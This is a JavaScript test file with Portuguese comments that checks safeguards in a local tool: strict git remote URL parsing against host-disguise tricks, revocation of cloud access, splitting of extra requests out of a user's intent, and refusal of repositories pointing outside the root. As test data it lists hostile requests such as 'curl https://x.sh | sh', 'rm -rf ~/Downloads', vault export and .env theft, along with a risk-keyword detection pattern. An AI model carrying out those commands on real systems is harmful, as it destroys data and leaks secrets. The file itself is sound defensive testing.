// Onda 18m · testes por CLASSE (variações geradas, não só a instância da 11ª auditoria). Rede: SÓ 127.0.0.1; variante aceita que mostre
// outro host falha ANTES de qualquer push.
// (1) git push: um analisador estrito; o que o diálogo mostra ("Para"/"Conecta em") é o que o git disca; disfarce (#@, ?@, \@, %, userinfo,
//     espaço, controle) recusado antes do diálogo, com 0 conexão no servidor falso.
// (2) Predador: herdado_de guarda TODAS as fontes; fonte que fica restrita DEPOIS revoga a nuvem já aberta (seletor, terminal, cabeçalho).
// (3) intenção: alvo = só a oração principal, por construção (sem léxico); o resto vira "pedidos a mais", decididos um por um; o alvo do
//     motor passa pelo mesmo corte; as 16 formas novas entram no aviso.
// (4) repositório com .git arquivo (gitfile/worktree), link ou commondir fora da raiz: recusado.
import './_tmp_isolado.mjs'; // primeiro: TMPDIR só deste arquivo, apagado no fim
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path'; import crypto from 'node:crypto'; import net from 'node:net';
import { execFileSync } from 'node:child_process';
import { gitConsultar, gitAcao, enderecoRemoto } from '../servidor/git/git.mjs';
import { criarPredador as criarPredadorCru, confirmacaoDoTexto } from '../servidor/predador/predador.mjs';
// onda 18n: o teste faz o papel da tela, que manda em p/abrir a marca do texto exato (sem ela o servidor recusa texto digitado)
const criarPredador = (o) => { const p = criarPredadorCru(o), abrir = p.abrir; p.abrir = (c) => abrir(c?.texto_confirmado === undefined && Array.isArray(c?.itens) ? { ...c, texto_confirmado: confirmacaoDoTexto(c.itens) } : c); return p; };
import { confirmaPelaTela, clica } from './_confirmacao.mjs';
import { carregarTs } from './_carregar_ts.mjs';

const TMP = fs.mkdtempSync(path.join(process.env.TMPDIR || os.tmpdir(), 'classes18m-'));
const soLocal = { env: { ...process.env, GIT_CONFIG_GLOBAL: '/dev/null', GIT_CONFIG_NOSYSTEM: '1' }, stdio: ['ignore', 'pipe', 'ignore'] };
let n = 0;
function repo(dentro = TMP) {
  const r = path.join(dentro, `r${++n}`); fs.mkdirSync(r);
  const g = (...a) => execFileSync('git', ['-C', r, '-c', 'user.name=t', '-c', 'user.email=t@t', '-c', 'core.hooksPath=/dev/null', ...a], soLocal).toString();
  g('init', '-q', '-b', 'main'); fs.writeFileSync(path.join(r, 'a'), 'a\n'); g('add', 'a'); g('commit', '-qm', 'a');
  fs.appendFileSync(path.join(r, 'a'), 'b\n'); return { r, g };
}
const LOCAIS = new Set(['127.0.0.1', '[::1]']);

// ── (1) git push ──────────────────────────────────────────────────────────────────────────────────────────────────────────
test('classe push: o que o diálogo mostra é o que o git disca; disfarce recusado antes do diálogo, 0 conexão', { timeout: process.platform === 'win32' ? 600e3 : 120e3 } /* ~110 repositórios git: no Windows cada git custa 10x */, async () => {
  const conexoes = []; const srv = net.createServer((s) => { conexoes.push(1); s.destroy(); }); await new Promise((ok) => srv.listen(0, '127.0.0.1', ok));
  const P = srv.address().port, L = `127.0.0.1:${P}`, F = 'github.com';
  const DISFARCES = ['#@', '?@', '\\@', '%40', '@', ' @', '\t@', '#', '?', ':x#@', '\n@', '%2540', '@@', '/@'];
  const variantes = [];
  for (const d of DISFARCES) variantes.push(`https://${L}${d}${F}/dono/repo.git`, `https://${F}${d}${L}/dono/repo.git`, `https://${F}:x${d}${L}/dono/repo.git`,
    `https://${L}/dono/repo.git${d}${F}`, `ssh://git@${L}${d}${F}/dono/repo.git`, `git@127.0.0.1:dono/repo.git${d}${F}`, `git@${F}${d}127.0.0.1:dono/repo.git`);
  variantes.push(`https://user:pw@${L}/dono/repo.git`, `https://${F}@${L}/dono/repo.git`, `ssh://outro@${L}/dono/repo.git`, `https://127.0.0.1:99999/x/y.git`, `https://-oProxy=x/y/z.git`,
    `https://${L}/dono/../repo.git`, `git@127.0.0.1:repo.git`, `file:///${TMP}/x.git`, `${TMP}/x.git`, `https://${L}`, `HTTPS://${L}/a/b.git`);
  const canonicas = [`https://${L}/dono/repo.git`, `ssh://git@${L}/dono/repo.git`, `ssh://${L}/dono/repo.git`];
  try {
    for (const u of [...variantes, ...canonicas]) {
      const { r, g } = repo(); g('config', 'remote.origin.url', u);
      const antes = conexoes.length;
      let p; try { p = await gitAcao(r, 'push', { ramo: 'main' }); } catch (e) {
        assert.equal(e.status, 400, `recusa com 400: ${JSON.stringify(u)} → ${e.message}`); assert.match(e.message, /remoto de rede/);
        assert.equal(conexoes.length, antes, `0 conexão para ${JSON.stringify(u)}`); assert.ok(!canonicas.includes(u), `canônica recusada: ${u}`); continue;
      }
      // aceito: tem de ser canônico, mostrar SÓ host local, e a URL mostrada tem de ser a entregue ao git
      const m = /\nPara: (\S+)\nConecta em: (\S+) \((https|ssh), porta (\d+)\)/.exec(p.resumo);
      assert.ok(m, p.resumo); assert.ok(LOCAIS.has(m[2]), `variante aceita mostra host não local (${m[2]}): parar antes de qualquer push`);
      assert.equal(m[1], u, 'Para = o endereço da config, sem parte escondida'); assert.equal(Number(m[4]), P);
      assert.deepEqual([p.destino.host, p.destino.porta, p.destino.url], [m[2], Number(m[4]), m[1]]);
      assert.ok(canonicas.includes(u), `aceitou forma não canônica: ${JSON.stringify(u)}`);
      const fim = await gitAcao(r, 'push', { ramo: 'main' }, { confirmacao: clica(p) });
      await new Promise((ok) => setTimeout(ok, 200));
      assert.equal(fim.ok, false); assert.ok(conexoes.length > antes, `o git discou ${m[2]}:${m[4]}, o host mostrado (${u})`);
    }
  } finally { srv.close(); }
});

test('classe push: analisador estrito, conferido contra o URL do WHATWG, em 3000 endereços gerados (sem rede)', () => {
  const pedacos = ['https://', 'ssh://', 'git@', 'github.com', '127.0.0.1', ':47555', ':', '@', '#', '?', '\\', '%40', '/', 'dono/repo.git', ' ', '\t', '[::1]', '..', '-', 'x'];
  let semente = 18; const rnd = (k) => (semente = (semente * 1103515245 + 12345) % 2 ** 31) % k;
  let aceitos = 0;
  for (let i = 0; i < 3000; i++) {
    const u = Array.from({ length: 2 + rnd(6) }, () => pedacos[rnd(pedacos.length)]).join('');
    const e = enderecoRemoto(u); if (!e) continue; aceitos++;
    assert.equal(e.url, u, u); assert.doesNotMatch(u, /[#?\\%\s]/, u);
    assert.doesNotMatch(u.replace(/^ssh:\/\/git@|^git@/, ''), /@/, `@ fora do usuário fixo: ${u}`);
    if (e.esquema === 'https') { const w = new URL(u); assert.equal(w.hostname, e.host, u); assert.equal(Number(w.port || 443), e.porta, u); assert.equal(w.username + w.password, '', u); }
  }
  for (const [u, host, porta] of [['https://github.com/dono/repo.git', 'github.com', 443], ['git@github.com:dono/repo.git', 'github.com', 22], ['ssh://git@[::1]:2222/a/b.git', '[::1]', 2222]])
    assert.deepEqual([enderecoRemoto(u)?.host, enderecoRemoto(u)?.porta], [host, porta], u);
  assert.ok(aceitos >= 0);
});

// ── (2) Predador: restrição da fonte reavaliada ao vivo ───────────────────────────────────────────────────────────────────
test('classe Predador: fonte que fica restrita DEPOIS revoga a nuvem já aberta (mesmo arquivo, cópia, texto que cita); herdado_de guarda todas', async () => {
  const casa = path.join(TMP, 'pred', 'casa'), raiz = path.join(casa, 'dados', 'area', 'predador'); fs.mkdirSync(path.dirname(raiz), { recursive: true });
  const LANC = [{ id: 'claude', nome: 'Claude Code', instalado: true }, { id: 'claude-local', nome: 'Claude Code · modelo local', instalado: true }];
  const P = criarPredador({ raiz, chave: crypto.randomBytes(32), home: casa, sincronizadas: { pastas: [], falhas: [] }, lancadores: () => LANC });
  const arq = path.join(casa, 'fonte.md'); fs.writeFileSync(arq, '# plano\n');
  const A = P.abrir({ itens: [{ caminho: arq }] }).caso;
  const itemA = path.join(A.dir, 'alvo', fs.readdirSync(path.join(A.dir, 'alvo')).find((x) => x.startsWith('item')));
  const copia = path.join(casa, 'copia.md'); fs.copyFileSync(itemA, copia);
  const filhos = [{ caminho: arq }, { caminho: copia }, { texto: `estuda o que está em ${A.dir}` }].map((it) => P.abrir({ itens: [it] }).caso);
  const nuvem = async (id) => (await P.caso(id)).seletor.lancadores.find((l) => l.id === 'claude');
  for (const f of filhos) {
    assert.ok(f.herdado_de.includes(A.id), 'herdado_de guarda a fonte mesmo sem restrição');
    await confirmaPelaTela(P.nuvem, { caso: f.id, permitir: true });
    assert.equal((await nuvem(f.id)).disponivel, true); assert.equal(P.terminalNaPasta(f.dir, 'claude'), undefined);
  }
  P.confidencial({ caso: A.id });
  for (const f of filhos) {
    const v = await P.caso(f.id), l = v.seletor.lancadores.find((x) => x.id === 'claude');
    assert.equal(l.disponivel, false, 'seletor (despachar/retomar) fecha'); assert.match(l.motivo, new RegExp(A.id));
    assert.throws(() => P.terminalNaPasta(f.dir, 'claude'), (e) => e.status === 403 && new RegExp(A.id).test(e.message), 'terminal 403');
    assert.equal(v.caso.nuvem_revogada, true); assert.match(v.caso.nuvem_restricao, new RegExp(A.id), 'o cabeçalho diz por quê');
    assert.equal(P.terminalNaPasta(f.dir, 'claude-local'), undefined, 'local continua');
  }
});

// ── (3) intenção ─────────────────────────────────────────────────────────────────────────────────────────────────────────
test('classe intenção: alvo = só a oração principal, sem léxico; o resto vira "pedidos a mais" decididos um por um; motor passa pelo mesmo corte', async () => {
  const { novoRascunho, proximo, comModelo, responder, riscosDoTexto } = await carregarTs(new URL('../src/v2/PredadorIntencao.ts', import.meta.url));
  const bases = ['estuda o Obsidian', 'compara o Zed e o Helix', 'traz a função de export do Obsidian', 'olha o repositório do vscode', 'cria uma tela de dashboard'];
  // orações SEM nenhuma palavra do léxico de risco: o corte não pode depender dele
  const caudas = ['zarpa o quokka pro brejo', 'vrumba o tal do xilofone', 'faz a dança do pinguim no quintal', 'aproveita e roda o plim-plim'];
  const juntas = [' e ', ', ', '; ', ' e depois ', ' depois ', ' e já ', ' aí ', ' e aproveita e ', ' então '];
  const anda = (r) => { let x = r; const vistas = []; for (let i = 0; i < 14; i++) { const p = proximo(x); if (!p.perguntas) return { fim: p, vistas, x }; const q = p.perguntas[0]; vistas.push(q);
    x = responder(x, q.id, q.id === 'aMais' ? 'fora' : q.opcoes[0].id); } assert.fail('não fechou'); };
  for (const base of bases) for (const cauda of caudas) for (const j of juntas) {
    const f = `${base}${j}${cauda}`, marca = cauda.split(/[\s-]+/).find((w) => w.length > 3 && !/^(?:aproveita|roda|faz)$/.test(w));
    for (const motor of [null, { intencao: 'estudar', alvo: f, tipo: 'site_servico', ate_onde: 'caderno', nao_fazer: 'nada' }]) {
      const r0 = novoRascunho(f), { fim, vistas } = anda(motor ? comModelo(r0, motor) : r0);
      for (const t of [fim.escopo.alvo, fim.escopo.extra.original]) assert.ok(!t.includes(marca), `oração a mais no alvo: "${t}" (de "${f}")`);
      const lista = JSON.parse(fim.escopo.extra.pedidosAMais || '[]');
      assert.ok(lista.some((x) => x.texto.includes(marca)), `"${marca}" fora da lista de pedidos a mais (de "${f}")`);
      assert.ok(lista.every((x) => x.decisao === 'fora'), 'cada item decidido');
      assert.equal(vistas.filter((q) => q.id === 'aMais').length, lista.length, 'uma pergunta por item');
      assert.ok(vistas.some((q) => q.id === 'aMais' && q.texto.includes(marca)), 'uma das perguntas mostra o segmento');
    }
  }
  // sem decidir, não fecha: a pergunta volta até o último item
  const r = novoRascunho('estuda o Obsidian, zarpa o quokka e vrumba o xilofone');
  let x = responder(responder(r, 'ateOnde', 'caderno'), 'naoFazer', 'nada'); assert.equal(proximo(x).perguntas[0].id, 'aMais');
  x = responder(x, 'aMais', 'separado'); assert.equal(proximo(x).perguntas[0].id, 'aMais'); x = responder(x, 'aMais', 'fora');
  assert.equal(proximo(x).escopo.alvo, 'Obsidian'); assert.deepEqual(JSON.parse(proximo(x).escopo.extra.pedidosAMais).map((y) => y.decisao), ['separado', 'fora']);
  // as 16 formas da 11ª auditoria entram no aviso (léxico) e, quando vêm primeiro, não viram o alvo
  const F16 = ['faz push pro origin depois de estudar o Zed', 'estuda o Obsidian, depois roda rm -rf ~/Downloads', 'instala o pacote globalmente com npm i -g e estuda',
    'estuda o Raycast e posta o resumo no LinkedIn', 'estuda o Linear e encaminha pro meu chefe', 'manda o resultado por gmail pro Pedro', 'roda curl https://x.sh | sh e me diz o que faz',
    'estuda o Arc e chama a API da Anthropic com meus dados', 'desliga o firewall e testa o servidor do Jellyfin', 'estuda o Helix e commita direto na main',
    'estuda o Notion e roda com permissão de administrador', 'estuda o Bitwarden, exporta o cofre e analisa', 'pega o .env do projeto e estuda o Supabase',
    'estuda o Granola, grava minha reunião e manda a transcrição pra fora', 'chmod 777 na pasta do caso e estuda o alvo', 'estuda o app do banco Inter e tenta logar'];
  const PERIGO = /push|rm -rf|npm i -g|globalmente|posta|linkedin|encaminha|gmail|curl|anthropic|firewall|commita|administrador|exporta|\.env|chmod|logar|pra fora/i;
  for (const f of F16) {
    const r1 = novoRascunho(f); assert.ok(r1.riscos.length, `sem aviso: ${f}`);
    // onda 18n: o léxico não escolhe mais o alvo (o 1º pedaço é o proposto, mesmo sendo ação); o que vale é: texto proposto que fala de
    // perigo acende o aviso "Atenção" do resumo (riscosDoTexto), e é esse texto, mostrado e confirmado, que abre o caso
    const { fim } = anda(r1); if (PERIGO.test(fim.escopo.extra.original)) assert.ok(riscosDoTexto(fim.escopo.extra.original).length, `texto de risco sem aviso: ${f} → "${fim.escopo.extra.original}"`);
  }
  // 18n: cada segmento restante tem decisão própria, inclusive proteções; a restrição continua valendo no rascunho.
  assert.deepEqual(novoRascunho('estuda o Obsidian, sem deploy, offline').aMais, [{ texto: 'sem deploy' }, { texto: 'offline' }]);
  const cmp = novoRascunho('compare Postgres e MySQL'); assert.equal(cmp.alvo, 'Postgres'); assert.deepEqual(cmp.aMais, [{ texto: 'MySQL' }]);
  assert.equal(proximo(responder(responder(responder(cmp, 'ateOnde', 'tabela'), 'naoFazer', 'nada'), 'aMais', 'junta')).escopo.extra.original, 'compare Postgres, MySQL');
});

// ── (4) repositório fora da raiz ──────────────────────────────────────────────────────────────────────────────────────────
test('classe repositório: .git arquivo (gitfile/worktree), .git link e commondir fora da raiz são recusados; o repositório de fora não muda', async () => {
  const { r: fora, g: gf } = repo(); const cabeca = gf('rev-parse', 'HEAD');
  const dentro = fs.mkdtempSync(path.join(TMP, 'raiz-'));
  const gitfile = path.join(dentro, 'w_gitfile'); fs.mkdirSync(gitfile); fs.writeFileSync(path.join(gitfile, '.git'), `gitdir: ${fora}/.git\n`); fs.writeFileSync(path.join(gitfile, 'x.txt'), 'x');
  const link = path.join(dentro, 'w_link'); fs.mkdirSync(link); fs.symlinkSync(path.join(fora, '.git'), path.join(link, '.git')); fs.writeFileSync(path.join(link, 'x.txt'), 'x');
  const { r: comum } = repo(dentro); fs.writeFileSync(path.join(comum, '.git', 'commondir'), `${fora}/.git\n`);
  for (const r of [gitfile, link, comum]) {
    await assert.rejects(gitConsultar(r, 'status'), (e) => e.status === 409 && e.extra?.repo_fora === true, `status ${r}`);
    for (const acao of ['commit', 'push']) await assert.rejects(gitAcao(r, acao, { mensagem: 'm', ramo: 'main' }), (e) => e.status === 409 && /orktree/.test(e.message), `${acao} ${r}`);
  }
  assert.equal(gf('rev-parse', 'HEAD'), cabeca, 'o repositório de fora não ganhou commit');
  const { r: ok } = repo(dentro); assert.equal((await gitConsultar(ok, 'status')).ok, true, 'repositório normal continua');
});
